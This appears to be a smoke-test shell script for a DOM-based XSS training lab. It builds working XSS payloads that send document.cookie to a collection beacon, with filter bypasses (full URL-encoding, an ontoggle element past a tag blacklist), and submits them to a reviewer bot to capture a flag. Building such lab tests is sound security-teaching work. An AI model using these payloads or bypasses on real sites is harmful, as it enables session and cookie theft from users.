# Smoke test for lab 08 — DOM-based XSS. Sourced by labs/smoke-test.sh.
#
# The exploit is client-side: craft a /view#<payload> link whose fragment, once read by
# the page's own JS and written to innerHTML, executes. Hand it to the reviewer bot via
# POST /api/report (it opens the link in a real DOM carrying the flag cookie), then read
# the value its browser beacons back from /api/collected. The payload lives ONLY in the
# fragment — the server never sees it.
# low/medium/high must capture the injected flag; impossible must capture nothing.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"
# Negatives: a weaker/sibling payload at a stronger tier must NOT execute.
#   medium: the low <svg onload> is stripped (tag blacklist).
#   high:   a non-encoded onload= is caught by the pre-decode handler filter.
SMOKE_NEG="medium high"

# The exfil primitive (jsdom has no fetch and won't fire <img onerror>, but <svg onload>
# via innerHTML DOES run, and XHR works): steal document.cookie to the /collect beacon.
XHR="var x=new XMLHttpRequest();x.open('GET','/collect?c='+encodeURIComponent(document.cookie));x.send()"

# Fully URL-encode a payload (hides even the "=" as %3D → defeats the high pre-decode filter).
urlenc() { node -e 'process.stdout.write(encodeURIComponent(process.argv[1]))' "$1"; }
# Encode everything EXCEPT "=" (leaves on...= literal → the high filter can see & strip it).
urlenc_keepeq() { node -e 'process.stdout.write(encodeURIComponent(process.argv[1]).replace(/%3D/g,"="))' "$1"; }

# Send a crafted /view#<frag> link to the reviewer bot, then return any leaked FLAG.
_xss_try() { # base_url encoded_fragment
  local B="$1" frag="$2"
  curl -s -o /dev/null -X POST "$B/api/report" \
    -H 'content-type: application/json' --data "{\"url\":\"/view#${frag}\"}"
  curl -s "$B/api/collected" | grep -oE 'FLAG\{[^}]+\}' | head -1
}

smoke_solve() { # base_url level
  local B="$1" level="$2" p
  case "$level" in
    low)             p="<svg onload=\"${XHR}\"></svg>";                 _xss_try "$B" "$(urlenc "$p")" ;;
    medium)          p="<details open ontoggle=\"${XHR}\"></details>";  _xss_try "$B" "$(urlenc "$p")" ;; # forgotten element
    high|impossible) p="<svg onload=\"${XHR}\"></svg>";                 _xss_try "$B" "$(urlenc "$p")" ;; # fully encoded → bypasses pre-decode filter
  esac
}

smoke_block() { # base_url level  — payload that MUST be blocked at this tier
  local B="$1" level="$2" p
  case "$level" in
    medium) p="<svg onload=\"${XHR}\"></svg>"; _xss_try "$B" "$(urlenc "$p")" ;;        # svg tag stripped after decode
    high)   p="<svg onload=\"${XHR}\"></svg>"; _xss_try "$B" "$(urlenc_keepeq "$p")" ;; # onload= visible to the filter → stripped
  esac
}
